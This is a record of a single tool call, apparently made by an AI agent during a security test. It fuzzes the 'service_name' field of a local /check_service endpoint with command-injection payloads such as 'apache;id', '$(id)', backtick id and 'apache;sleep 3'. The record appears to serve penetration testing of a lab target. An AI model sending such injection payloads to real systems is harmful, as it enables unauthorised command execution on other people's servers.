# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"service_name\":\"{{params(p)}}\"}","concurrent":1,"content-type":"application/json","fuzztag":true,"max-requests":8,"method":"POST","timeout":20,"url":"http://127.0.0.1:32976/check_service","variables":{"p":["apache;id","apache|id","apache\u0026\u0026id","$(id)","`id`","apache;sleep 3","apache;echo AAAABBBB","nonexistentsvc"]}},"identifier":"injection_probe_variants"}
```

